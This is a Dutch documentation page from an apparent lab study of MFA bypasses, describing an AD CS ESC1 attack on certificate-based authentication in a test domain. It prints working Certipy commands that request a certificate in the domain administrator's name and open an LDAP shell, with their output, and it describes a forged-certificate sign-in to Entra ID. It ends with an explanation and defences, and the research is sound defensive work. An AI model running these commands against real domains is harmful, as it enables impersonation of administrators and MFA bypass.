---
title: "Pad D — PKI en CBA"
nav_order: 4
parent: "De vier paden"
---

# Pad D — PKI en CBA

| | |
|---|---|
| **Kernvraag** | Is de certificaatketen zelf het zwakke punt? |
| **Dekt** | Certificate-based authentication |
| **Opstelling** | Attacker Linux (Kali) met Certipy; DC met AD CS; Entra CBA |
| **Status** | Getest; gedocumenteerd in PB-10 en aangevuld op 03/12/2026. Het bewijs van de MFA-omzeiling in de cloud is nog niet sluitend |

## De aanvalsketen

```mermaid
flowchart LR
    F["1. certipy find<br/>CA's, templates, rechten"] --> V["2. kwetsbare template<br/>Supply in the request"]
    V --> R["3. certipy req<br/>certificaat op andermans naam"]
    R --> A1["4a. certipy auth<br/>on-prem als Administrator"]
    R --> A2["4b. browser<br/>Entra CBA telt als MFA"]
```

## Opstelling

| Onderdeel | Waarde |
|---|---|
| Domein en DC | `mfalab.local`, DC op `192.168.10.10` met AD CS |
| CA | `mfalab-WIN-USEK4ELNA6C-CA-1` (root-CA, geldig 21/10/2026 tot 21/10/2031) |
| Kwetsbare template | `Copy of User`: "Supply in the request", Client Authentication, Enroll voor Authenticated Users, geen manager-goedkeuring |
| Entra: vertrouwde CA | Root-certificaat van de CA geüpload als Base-64 `.cer`; geen CRL-endpoint ingesteld |
| Entra: CBA | Ingeschakeld voor de groep `MFA3-CBA-groupZ`. Protection level multi-factor; username binding op `userPrincipalName` met low affinity |
| Entra: Conditional Access | `MFA3-CBA-requireZ`: groep `MFA3-CBA-groupZ`, All resources, Require multifactor authentication |
| Testgebruiker cloud | `MFA3-CBA-user` |

## Uitgevoerde aanval: ESC1

De aanval misbruikt een certificaattemplate waarin "Supply in the request" aanstaat: de aanvrager kiest dan zelf op welke naam het certificaat wordt uitgegeven.


| Stap | Wat er gebeurt |
|---|---|
| 1 | Kwetsbare template in AD CS vinden: "Supply in the request" staat aan |
| 2 | Certificaat aanvragen op een zelfgekozen naam: voor de domeinbeheerder en voor een Entra-testgebruiker |
| 3 | Aanmelden met dat certificaat: on-prem met Certipy, in de cloud via de browser |

Resultaat: geslaagd on-prem; in de cloud aangemeld met het vervalste certificaat.

- **On-prem:** aangemeld als Administrator via LDAPS op de domain controller.
- **Cloud:** aangemeld met het vervalste certificaat, zonder dat de Authenticator-app nodig was. Entra ID telde het certificaat als MFA: het sign-in log toont een MFA-claim in het token. Of daarmee een afgedwongen MFA-policy is omzeild, is nog niet sluitend aangetoond (zie het sign-in log in PB-10).

## Commando's

Certificaat voor de domeinbeheerder aanvragen en ermee aanmelden (Certipy v5.1.0). Op 03/12/2026 is de aanvraag herhaald als de gewone gebruiker `testuser@mfalab.local`, met hetzelfde resultaat: een certificaat op naam van de domeinbeheerder.

```
certipy req -u Administrator@mfalab.local -p '<wachtwoord>' -dc-ip 192.168.10.10 -ca mfalab-WIN-USEK4ELNA6C-CA-1 -template "Copy of User" -upn administrator@mfalab.local
certipy auth -pfx administrator.pfx -dc-ip 192.168.10.10 -ldap-shell
```

```
[*] Got certificate with UPN 'administrator@mfalab.local'
[*] Connecting to 'ldaps://192.168.10.10:636'
[*] Authenticated to '192.168.10.10' as: 'u:MFALAB\\Administrator'
```

De certificaten zijn daarnaast aangevraagd in `certmgr.msc`: één met UPN `administrator@mfalab.local` en één met Common name `DitMagAllesZijn` en de UPN van `MFA3-CBA-user`. Met dat tweede certificaat is in een InPrivate-venster aangemeld op `myapps.microsoft.com`.

![certipy auth: aangemeld via LDAPS als MFALAB\Administrator]({{ '/assets/img/pb10-16-certipy-auth.jpg' | relative_url }})

![De browser biedt het vervalste certificaat DitMagAllesZijn aan voor de aanmelding bij Entra ID]({{ '/assets/img/pb10-17-certificaatkeuze-entra.jpg' | relative_url }})

Alle stappen, de volledige uitvoer en de 17 screenshots staan in [PB-10]({{ '/playbooks/pb-10-esc1/' | relative_url }}).

{: .todo }
> Nog aan te vullen door de eigenaar van Pad D: uit het sign-in log de gebruiker, het tabblad Authentication details en het tabblad Conditional Access, zodat vaststaat dat een policy met Require MFA is toegepast (het log toont nu "Single-factor authentication"); welke policy gold voor `MFA3-CBA-user` (`MFA3-CBA-requireZ` of `12-MFA4-CBA-require`); `certipy auth` met het certificaat dat als `testuser` is aangevraagd. Nog niet uitgevoerd: de controletest met de verdediging aan en de intrekkingstest. Details in [PB-10]({{ '/playbooks/pb-10-esc1/' | relative_url }}).

**Waarom de aanval slaagt.** Het protocol zelf is niet gebroken. Entra ID vertrouwt elk certificaat dat door de geconfigureerde CA is uitgegeven en dat op een account past. De vraag "wie is deze gebruiker" is daardoor verschoven naar "wie mag bij deze CA een certificaat op die naam krijgen". Een fout in één template volstaat om elke gebruiker te imiteren, inclusief het MFA-bewijs.

**Verdediging.** "Supply in the request" uitschakelen of manager-goedkeuring vereisen op templates met clientauthenticatie; inschrijfrechten beperken; sterke certificaatmapping in Entra CBA (op basis van uitgever en serienummer of SKI in plaats van alleen de naam); intrekkingscontrole afdwingen; de CA monitoren als een systeem van het hoogste niveau.


Playbook: [PB-10 ESC1 op CBA]({{ '/playbooks/pb-10-esc1/' | relative_url }}). Theorie: [Protocollen]({{ '/theorie/protocollen/' | relative_url }}).
